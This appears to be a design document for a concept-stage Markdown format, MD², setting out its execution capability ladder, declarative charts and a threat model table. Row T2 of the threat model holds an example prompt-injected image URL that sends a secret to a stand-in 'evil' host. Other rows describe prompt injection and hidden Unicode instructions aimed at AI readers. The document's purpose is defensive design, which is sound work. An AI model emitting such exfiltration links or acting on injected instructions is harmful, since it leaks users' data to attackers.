# MD² Security Model

> **Principle:** a document is **data by default**. Rendering it, previewing it, packing it or feeding it to an AI must never execute anything.
> Visuals are **declarative**. Code execution comes **last**: opt-in, sandboxed and attributable.

> [!NOTE]
> This is a design document for a concept-stage project. No part of it is implemented or audited yet.

![MD² capability ladder](assets/md2-security-ladder.svg)

## 1. Capability ladder

| Level | What | How it is rendered | Default |
| --- | --- | --- | --- |
| **L0 · Text** | CommonMark + GFM, **no raw HTML**, images only from hashed local assets | Any viewer, sanitised | Always on. **The only level used for AI context (llm view).** |
| **L1 · Declarative visuals** | Math, Mermaid, Vega-Lite (data by hash), sanitised SVG | Trusted renderer bundled with the host, strict mode, no network | On in viewers and previews |
| **L2 · Static outputs** | Results of earlier runs: images, tables, values | Displayed as assets, **never executed**; signed provenance | On (display only) |
| **L3 · Sandboxed compute** | Python via Pyodide, pipeline plugins via WASM (wasmtime / Extism) | No network, declared inputs only, CPU/memory/time limits | Opt-in per document |
| **L4 · Native execution** | Full kernels (Python, R, shell …) | Container or microVM, capability manifest | **Last resort**, explicit human approval |

Hard rules:

1. **Opening, previewing, packing, converting and AI ingestion never go above L2.**
2. L3 and L4 need an explicit user action *per document*. Re-running is not automatic, even when outputs are stale.
3. Code with `by=ai:*` provenance or `trust<internal` **cannot** run at L4 without a human review flag.
4. L3/L4 runs produce **L2 outputs**: hashed, with a record of inputs, environment and runner. Readers see outputs and never need to execute.

## 2. Graphics without code execution

Most "code" in documents exists only to draw a chart. MD² moves charts **down the ladder** from L4 (run Python to make a PNG) to L1 (declare the chart):

| Approach | Level | Security | AI-readable | Diffable | Size |
| --- | --- | --- | --- | --- | --- |
| Python/matplotlib → PNG at render time | L4 | Arbitrary code | Pixels only | No | Large |
| Pre-rendered PNG/SVG (output) | L2 | Safe to display | Pixels or SVG text | No | Medium |
| **Vega-Lite spec + hashed CSV** | **L1** | **No document code**; spec interpreted by a trusted library | **Yes: data + encoding** | **Yes** | **Small** |
| **Mermaid diagram** | **L1** | Strict mode, no HTML labels | **Yes: text** | **Yes** | **Tiny** |
| Sanitised SVG | L1 | Scripts, `foreignObject` and external refs stripped | Partially | Yes | Small |

Example: a chart is **data plus a declaration**, not a program:

````markdown
```vega-lite md2:chart #fig-recall data=sha256:4be1….csv
{
  "mark": "bar",
  "encoding": {
    "x": {"field": "group", "type": "nominal"},
    "y": {"field": "recall", "type": "quantitative"}
  }
}
```
````

- On GitHub it degrades to a readable JSON block. The package can also carry a pre-rendered SVG fallback (L2).
- An AI reads the **CSV and the encoding**, so it can answer "what was the recall in group B?" exactly, instead of guessing from pixels.
- Vega expressions are evaluated with a CSP-safe **interpreter** (`vega-interpreter`), not `eval`, and remote data URLs are rejected.

## 3. Threat model

| # | Threat | Plain Markdown | MD² mitigation |
| --- | --- | --- | --- |
| T1 | **XSS via raw HTML** | CommonMark allows raw HTML; safety depends on each renderer's sanitiser | Raw HTML is **not part of MD²** (only `md2:` comments); renderers sanitise anything else (DOMPurify-class) |
| T2 | **Data exfiltration via image URLs** (e.g. a prompt-injected `![](https://evil/?q=SECRET)` in AI chat UIs) | Remote images load automatically | Images are **content-addressed local assets**; remote URLs are not fetched at L0–L2 and are neutralised in llm views |
| T3 | **Tracking pixels / remote content changes** | Any URL, fetched live | Hash-pinned assets; content cannot change after review |
| T4 | **`javascript:` and other dangerous links** | Renderer-dependent | URI scheme allowlist (`https`, `doi`, `mailto`, `#id`, `sha256`) |
| T5 | **Script in SVG** | Inline/embedded SVG can carry scripts | SVG sanitised at pack time; `foreignObject` and external refs removed |
| T6 | **Diagram/chart renderer injection** | n/a | Mermaid `securityLevel: strict`; Vega via interpreter; pinned, audited renderer versions (both projects have had XSS advisories in the past) |
| T7 | **Prompt injection from ingested content** | Instructions and data are the same kind of text | `trust` levels; only trusted `md2:instruction` blocks are instructions; untrusted chunks are fenced as data (see [AI-CONTEXT.md](AI-CONTEXT.md#5-trust-boundaries-and-prompt-injection)) |
| T8 | **Invisible Unicode** (tag chars, bidi overrides, zero-width) hiding instructions | Passes through | Stripped or flagged at ingest; visible in `md2 lint` |
| T9 | **Archive attacks**: zip-slip paths, decompression bombs | n/a (single file) | Package paths are flat hashes; size ratio and total size limits; streaming decoder with caps |
| T10 | **Tampered package** | n/a | Manifest lists the hash of every part; optional signatures (Sigstore / minisign) |
| T11 | **Malicious executable code** | Code blocks are inert, which is safe but gives no reproducibility | L3 WASM sandbox, L4 container/microVM, human approval, no network by default |
| T12 | **AI-generated code run blindly** | No provenance | `by=ai:*` provenance; L4 blocked without review |
| T13 | **Malicious pipeline stage / plugin** | n/a | Stages run as WASM plugins with declared capabilities; stage hashes recorded in the manifest |

## 4. Defaults by context

| Context | Max level | Notes |
| --- | --- | --- |
| GitHub / any Markdown viewer | (their own) | MD² annotations are comments, so they are inert there |
| MD² viewer / VS Code preview | L2 | L1 renderers bundled; no network |
| AI context (llm view) | **L0** | Charts as data tables + spec summaries; images as alt text + hash |
| CI pipeline (`md2 verify`) | L3 | Re-run sandboxed chunks to check that L2 outputs still match |
| Author's workstation | L4 on explicit request | Per-document approval, logged in provenance |

## 5. Open questions

- Should L3 Pyodide be the *only* supported compute for shared documents, with L4 reserved for local authoring?
- Signature scheme: Sigstore (keyless, needs network) vs minisign (simple, offline).
- How to express a capability manifest for L4 (filesystem, network, GPU)?
- Is a `trust` level per block enough, or do we need per-span trust for quoted material inside trusted text?
